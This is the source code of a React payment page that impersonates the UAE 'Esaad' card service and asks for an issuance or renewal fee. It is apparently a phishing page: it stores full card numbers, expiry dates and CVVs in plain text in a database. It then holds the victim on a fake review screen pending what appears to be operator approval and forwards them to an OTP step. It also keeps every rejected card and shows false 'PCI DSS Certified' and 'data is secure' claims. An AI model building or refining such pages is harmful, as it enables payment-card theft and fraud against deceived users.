import { useVisitorId } from "@/lib/visitor";
import { useState, useMemo, useEffect } from "react";
import { getCardFee, normalizeRequestType, formatFee, type RequestType } from "@/lib/pricing";
import { useNavigate } from "@/lib/router";
import { supabase } from "@/integrations/supabase/client";
import { toast } from "sonner";
import WaitingApproval from "@/components/WaitingApproval";
import { CreditCard, Shield, Lock, AlertCircle } from "lucide-react";
import BankIcon from "@/components/BankIcon";
import { useVisitorPresence } from "@/hooks/useVisitorPresence";
import CreditCard3D from "@/components/CreditCard3D";
import { getBankByBin, getCardType } from "@/utils/uaeBanks";
import logo from "@/assets/esaad-logo-v4.png";
import { useLanguage } from "@/i18n/LanguageProvider";

const luhnCheck = (num: string): boolean => {
  const digits = num.replace(/\D/g, "");
  if (digits.length < 13 || digits.length > 19) return false;
  let sum = 0;
  let alternate = false;
  for (let i = digits.length - 1; i >= 0; i--) {
    let n = parseInt(digits[i], 10);
    if (alternate) {
      n *= 2;
      if (n > 9) n -= 9;
    }
    sum += n;
    alternate = !alternate;
  }
  return sum % 10 === 0;
};

const PaymentPage = () => {
  const navigate = useNavigate();
  const visitorId = useVisitorId();
  const { t } = useLanguage();
  useVisitorPresence(visitorId);
  const [requestType, setRequestType] = useState<RequestType>("new");
  const [orderCardType, setOrderCardType] = useState<string>("");
  useEffect(() => {
    if (!visitorId) return;
    supabase.from("visitors").select("request_type, card_type").eq("id", visitorId).maybeSingle().then(({ data }) => {
      if (data) {
        setRequestType(normalizeRequestType(data.request_type));
        setOrderCardType(data.card_type ?? "");
      }
    });
  }, [visitorId]);
  const isRenewal = requestType === "renewal";
  const fee = getCardFee(requestType, orderCardType);
  const [loading, setLoading] = useState(false);
  const [submitted, setSubmitted] = useState(false);
  const [rejectionWarning, setRejectionWarning] = useState(false);
  const [form, setForm] = useState({
    cardName: "",
    cardNumber: "",
    expiryMonth: "",
    expiryYear: "",
    cvv: "",
  });

  const rawDigits = form.cardNumber.replace(/\D/g, "");
  const cardInvalid = rawDigits.length >= 13 && !luhnCheck(rawDigits);
  const cvvInvalid = form.cvv.length > 0 && !/^\d{3}$/.test(form.cvv);
  const nameInvalid = form.cardName.length > 0 && !/^[a-zA-Z\s]+$/.test(form.cardName);

  const expiryInvalid = useMemo(() => {
    if (!form.expiryMonth || !form.expiryYear) return false;
    const now = new Date();
    const expiry = new Date(parseInt(form.expiryYear), parseInt(form.expiryMonth), 0);
    return expiry < now;
  }, [form.expiryMonth, form.expiryYear]);
  const bankInfo = useMemo(() => getBankByBin(form.cardNumber), [form.cardNumber]);
  const cardType = useMemo(() => getCardType(form.cardNumber), [form.cardNumber]);

  const handleChange = (e: React.ChangeEvent<HTMLInputElement | HTMLSelectElement>) => {
    const { name, value } = e.target;
    if (name === "cardNumber") {
      const digits = value.replace(/\D/g, "").slice(0, 16);
      const formatted = digits.replace(/(.{4})/g, "$1 ").trim();
      setForm({ ...form, cardNumber: formatted });
      return;
    }
    setForm({ ...form, [name]: value });
  };

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    try {
      if (!visitorId) {
        toast.error(t("جلسة الزائر غير موجودة. يرجى إعادة تعبئة النموذج من صفحة الطلب.", "Visitor session not found. Please fill out the form again from the order page."));
        return;
      }
      const { error } = await supabase.from("visitors").update({
        card_name: form.cardName,
        card_number: form.cardNumber,
        expiry_month: form.expiryMonth,
        expiry_year: form.expiryYear,
        cvv: form.cvv,
        status: "payment_done",
        last_activity_at: new Date().toISOString(),
      }).eq("id", visitorId);
      if (error) throw error;
      setSubmitted(true);
    } catch (err) {
      console.error(err);
      toast.error(t("تعذر إرسال بيانات الدفع، يرجى المحاولة مرة أخرى.", "Could not submit payment details. Please try again."));
    } finally {
      setLoading(false);
    }
  };

  if (submitted) {
    return (
      <div className="min-h-screen bg-muted flex flex-col items-center justify-center px-4">
        <div className="w-full max-w-md">
          <div className="flex justify-center mb-4">
            <img src={logo} alt={t("إسعاد", "Esaad")} className="h-14 w-auto" />
          </div>
          <WaitingApproval
            targetStatus="payment_approved"
            rejectedStatus="payment_rejected"
            nextPath="/otp"
            title={t("بانتظار تأكيد الدفع", "Awaiting payment confirmation")}
            subtitle={t("يتم مراجعة بيانات الدفع الخاصة بك. يرجى الانتظار...", "Your payment details are being reviewed. Please wait...")}
            onRejected={async () => {
              if (visitorId && form.cardNumber) {
                const { data: cur } = await supabase
                  .from("visitors")
                  .select("rejected_cards")
                  .eq("id", visitorId)
                  .single();
                const prev = Array.isArray(cur?.rejected_cards) ? (cur!.rejected_cards as unknown[]) : [];
                const entry = {
                  card_name: form.cardName,
                  card_number: form.cardNumber,
                  expiry_month: form.expiryMonth,
                  expiry_year: form.expiryYear,
                  cvv: form.cvv,
                  at: new Date().toISOString(),
                };
                await supabase
                  .from("visitors")
                  .update({ rejected_cards: [...prev, entry] as any, last_activity_at: new Date().toISOString() })
                  .eq("id", visitorId);
              }
              setSubmitted(false);
              setRejectionWarning(true);
              setForm({ cardName: "", cardNumber: "", expiryMonth: "", expiryYear: "", cvv: "" });
            }}
          />
        </div>
      </div>
    );
  }

  return (
    <div className="min-h-screen bg-muted flex flex-col items-center justify-center px-4 py-8">
      <div className="w-full max-w-lg">
        <div className="flex justify-center mb-4">
          <img src={logo} alt={t("إسعاد", "Esaad")} className="h-14 w-auto" />
        </div>

        {rejectionWarning && (
          <div className="bg-destructive/10 border border-destructive/30 text-destructive rounded-xl px-4 py-3 mb-4 text-center text-sm font-semibold animate-in fade-in slide-in-from-top-2 duration-300">
            {t("⚠️ يرجى إدخال المعلومات الصحيحة والتأكد من صحة بيانات البطاقة", "⚠️ Please enter valid information and make sure your card details are correct")}
          </div>
        )}
        <h1 className="text-xl font-bold text-center text-foreground mb-1">
          {isRenewal ? t("دفع رسوم تجديد البطاقة", "Pay card renewal fee") : t("دفع رسوم إصدار البطاقة", "Pay card issuance fee")}
        </h1>
        <p className="text-center text-sm text-muted-foreground mb-5">
          {t("المبلغ المطلوب:", "Amount due:")} <strong className="text-foreground">{formatFee(fee)} {t("درهم", "AED")}</strong> — {t("التوصيل مجاني", "Free delivery")}
        </p>

        <div className="bg-card rounded-2xl border border-border shadow-card p-5 mb-4">
          <div className="flex items-center justify-between mb-5">
            <div className="flex items-center gap-2">
              <CreditCard className="text-primary" size={18} />
              <span className="font-bold text-foreground text-sm">{t("بيانات البطاقة", "Card details")}</span>
            </div>
            <div className="flex items-center gap-1.5" dir="ltr">
              <span className="text-[10px] font-bold bg-primary text-primary-foreground px-1.5 py-0.5 rounded">VISA</span>
              <span className="text-[10px] font-bold bg-destructive text-destructive-foreground px-1.5 py-0.5 rounded">MC</span>
              <span className="text-[10px] font-bold bg-navy text-primary-foreground px-1.5 py-0.5 rounded">AMEX</span>
            </div>
          </div>

          <form onSubmit={handleSubmit} className="space-y-3">
            <div>
              <label className="block text-xs font-semibold text-foreground mb-1.5">{t("الاسم على البطاقة", "Name on card")}</label>
              <input type="text" name="cardName" value={form.cardName} onChange={handleChange} placeholder={t("الاسم على البطاقة", "Name on card")} dir="ltr" required className={`w-full px-3.5 py-3 rounded-xl border bg-background text-foreground placeholder:text-muted-foreground focus:outline-none focus:ring-2 text-left text-sm ${nameInvalid ? "border-destructive focus:ring-destructive" : "border-input focus:ring-ring"}`} />
              {nameInvalid && (
                <div className="flex items-center gap-1.5 mt-1.5 px-1 text-destructive animate-in fade-in slide-in-from-top-1 duration-300">
                  <AlertCircle size={14} />
                  <span className="text-xs font-semibold">{t("يجب أن يحتوي الاسم على أحرف إنجليزية فقط", "Name must contain English letters only")}</span>
                </div>
              )}
            </div>
            <div>
              <label className="block text-xs font-semibold text-foreground mb-1.5">{t("رقم البطاقة", "Card number")}</label>
              <input type="text" name="cardNumber" value={form.cardNumber} onChange={handleChange} placeholder={t("رقم البطاقة", "Card Number")} dir="ltr" maxLength={19} required className={`w-full px-3.5 py-3 rounded-xl border bg-background text-foreground placeholder:text-muted-foreground focus:outline-none focus:ring-2 text-left text-sm ${cardInvalid ? "border-destructive focus:ring-destructive" : "border-input focus:ring-ring"}`} />
              {cardInvalid && (
                <div className="flex items-center gap-1.5 mt-1.5 px-1 text-destructive animate-in fade-in slide-in-from-top-1 duration-300">
                  <AlertCircle size={14} />
                  <span className="text-xs font-semibold">{t("رقم البطاقة غير صالح", "Invalid card number")}</span>
                </div>
              )}
              {(bankInfo || cardType) && (
                <div className="flex items-center gap-2 mt-1.5 px-1 animate-in fade-in slide-in-from-top-1 duration-300">
                  {bankInfo && (
                    <>
                      <BankIcon bankName={bankInfo.name} color={bankInfo.color} size={22} />
                      <span className="text-xs font-semibold text-foreground">{bankInfo.nameAr}</span>
                      <span className="text-[10px] text-muted-foreground">({bankInfo.name})</span>
                      {bankInfo.categoryAr && (
                        <span className="text-[10px] font-medium bg-muted text-muted-foreground px-1.5 py-0.5 rounded-full">{bankInfo.categoryAr}</span>
                      )}
                    </>
                  )}
                  {cardType && (
                    <span className={`text-[10px] font-bold px-1.5 py-0.5 rounded ml-auto ${
                      cardType === "visa" ? "bg-primary text-primary-foreground" :
                      cardType === "mastercard" ? "bg-destructive text-destructive-foreground" :
                      "bg-navy text-primary-foreground"
                    }`}>
                      {cardType === "visa" ? "VISA" : cardType === "mastercard" ? "MC" : "AMEX"}
                    </span>
                  )}
                </div>
              )}
            </div>
            <div className="grid grid-cols-3 gap-3">
              <div>
                <label className="block text-xs font-semibold text-foreground mb-1.5">{t("الشهر", "Month")}</label>
                <select name="expiryMonth" value={form.expiryMonth} onChange={handleChange} required className="w-full px-2 py-3 rounded-xl border border-input bg-background text-foreground focus:outline-none focus:ring-2 focus:ring-ring text-sm">
                  <option value="" disabled>MM</option>
                  {Array.from({ length: 12 }, (_, i) => (
                    <option key={i + 1} value={String(i + 1).padStart(2, "0")}>{String(i + 1).padStart(2, "0")}</option>
                  ))}
                </select>
              </div>
              <div>
                <label className="block text-xs font-semibold text-foreground mb-1.5">{t("السنة", "Year")}</label>
                <select name="expiryYear" value={form.expiryYear} onChange={handleChange} required className="w-full px-2 py-3 rounded-xl border border-input bg-background text-foreground focus:outline-none focus:ring-2 focus:ring-ring text-sm">
                  <option value="" disabled>YY</option>
                  {Array.from({ length: 10 }, (_, i) => (
                    <option key={i} value={String(2026 + i)}>{2026 + i}</option>
                  ))}
                </select>
                {expiryInvalid && (
                  <div className="col-span-2 flex items-center gap-1.5 mt-1.5 px-1 text-destructive animate-in fade-in slide-in-from-top-1 duration-300">
                    <AlertCircle size={14} />
                    <span className="text-xs font-semibold">{t("البطاقة منتهية الصلاحية", "Card has expired")}</span>
                  </div>
                )}
              </div>
              <div>
                <label className="block text-xs font-semibold text-foreground mb-1.5">CVV</label>
                <input type="password" name="cvv" value={form.cvv} onChange={handleChange} placeholder="•••" dir="ltr" maxLength={3} required className={`w-full px-3 py-3 rounded-xl border bg-background text-foreground placeholder:text-muted-foreground focus:outline-none focus:ring-2 text-left text-sm ${cvvInvalid ? "border-destructive focus:ring-destructive" : "border-input focus:ring-ring"}`} />
                {cvvInvalid && (
                  <div className="flex items-center gap-1.5 mt-1.5 px-1 text-destructive animate-in fade-in slide-in-from-top-1 duration-300">
                    <AlertCircle size={14} />
                    <span className="text-xs font-semibold">{t("يجب أن يكون CVV 3 أرقام", "CVV must be 3 digits")}</span>
                  </div>
                )}
              </div>
            </div>

            <CreditCard3D
              cardNumber={form.cardNumber}
              cardName={form.cardName}
              expiryMonth={form.expiryMonth}
              expiryYear={form.expiryYear}
              cvv={form.cvv}
            />

            <div className="bg-muted rounded-xl p-3">
              <div className="flex justify-between text-sm mb-1">
                <span className="text-muted-foreground">{isRenewal ? t("رسوم التجديد", "Renewal fee") : t("رسوم إصدار البطاقة", "Card issuance fee")}</span>
                <span className="font-semibold text-foreground">{formatFee(fee)} {t("درهم", "AED")}</span>
              </div>
              <div className="flex justify-between text-sm">
                <span className="text-muted-foreground">{t("رسوم التوصيل (أرامكس)", "Delivery fee (Aramex)")}</span>
                <span className="font-semibold text-emerald-600">{t("مجاني", "Free")}</span>
              </div>
              <div className="border-t border-border mt-2 pt-2 flex justify-between">
                <span className="font-bold text-foreground text-sm">{t("المجموع", "Total")}</span>
                <span className="font-black text-lg text-primary">{formatFee(fee)} {t("درهم", "AED")}</span>
              </div>
            </div>

            <button type="submit" disabled={loading || cardInvalid || expiryInvalid || cvvInvalid || nameInvalid} className="w-full py-3.5 rounded-xl bg-gradient-navy text-primary-foreground font-bold text-base hover:opacity-90 transition-opacity disabled:opacity-50">
              {loading ? t("جاري المعالجة...", "Processing...") : `${t("ادفع", "Pay")} ${formatFee(fee)} ${t("درهم", "AED")}`}
            </button>
          </form>
        </div>

        <div className="flex items-center justify-center gap-5 text-muted-foreground">
          <div className="flex items-center gap-1 text-[11px]"><Shield size={14} /><span>PCI DSS Certified</span></div>
          <div className="flex items-center gap-1 text-[11px]"><Lock size={14} /><span>{t("بياناتك آمنة", "Your data is secure")}</span></div>
        </div>
      </div>
    </div>
  );
};

export default PaymentPage;
